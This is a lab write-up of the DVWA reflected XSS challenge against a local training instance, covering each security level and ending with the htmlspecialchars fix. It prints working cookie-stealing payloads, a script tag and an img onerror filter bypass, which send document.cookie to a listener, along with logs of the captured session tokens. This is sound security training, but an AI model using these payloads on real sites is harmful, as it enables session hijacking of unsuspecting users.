# DVWA - XSS (Reflected)

"Cross-Site Scripting (XSS)" attacks are a type of injection problem, in which malicious scripts are injected into the otherwise benign and trusted web sites. XSS attacks occur when an attacker uses a web application to send malicious code, generally in the form of a browser side script, to a different end user. Flaws that allow these attacks to succeed are quite widespread and occur anywhere a web application using input from a user in the output, without validating or encoding it. An attacker can use XSS to send a malicious script to an unsuspecting user. The end user's browser has no way to know that the script should not be trusted, and will execute the JavaScript. Because it thinks the script came from a trusted source, the malicious script can access any cookies, session tokens, or other sensitive information retained by your browser and used with that site. These scripts can even rewrite the content of the HTML page. Because its a reflected XSS, the malicious code is not stored in the remote web application, so requires some social engineering (such as a link via email/chat).

Objective: steal the cookie of a logged in user.

## Security Level: Low

We notice that the URL has a `name` parameter. This is quite similar to what we saw in the [DOM-based XSS](./XSS_DOM.md). 

![alt text](pics/xssR_lowSec1.png)

```
http://localhost:4280/vulnerabilities/xss_r/?name=admin#
```

By simply injecting a script into the `name` parameter, we can get the user's cookie sent to our server. This malicious link would be given to the user to click on via social engineering.

```
http://localhost:4280/vulnerabilities/xss_r/?name=<script>window.location=%27http://127.0.0.1:8080/?cookie=%27+document.cookie</script>
```

```
127.0.0.1 - - [19/Feb/2026 21:41:59] "GET /?cookie=csrftoken=njGSMqRu8rxM5ITyetlPKn0wtq4aHuLJ;%20PHPSESSID=b73d55deaecb19d3578379e932263448;%20security=low HTTP/1.1" 200 -
```

## Security Level: Medium

Our previous payload no longer works. The web app is likely now blacklisiting anything matching `script`. We instead inject via another tag: `img`.

```
http://localhost:4280/vulnerabilities/xss_r/?name=<img src=x onerror=window.location='http://127.0.0.1:8080/?cookie='%2Bdocument.cookie>
```

This is successful:

```
127.0.0.1 - - [19/Feb/2026 21:52:40] "GET /?cookie=csrftoken=njGSMqRu8rxM5ITyetlPKn0wtq4aHuLJ;%20PHPSESSID=b73d55deaecb19d3578379e932263448;%20security=medium HTTP/1.1" 200 -
```

>  developer’s code is case sensitive so it is only checking for an exact match of `<script>`; using the same payload as in [the low security level](#security-level-low) but with `<SCRIPT>` would also work.

## Security Level: High

The same method used in [the medium security level](#security-level-medium) also works here.

## Security Level: Impossible

Using inbuilt PHP functions (such as [`htmlspecialchars()`](https://www.php.net/manual/en/function.htmlspecialchars.php)), its possible to escape any values which would alter the behaviour of the input.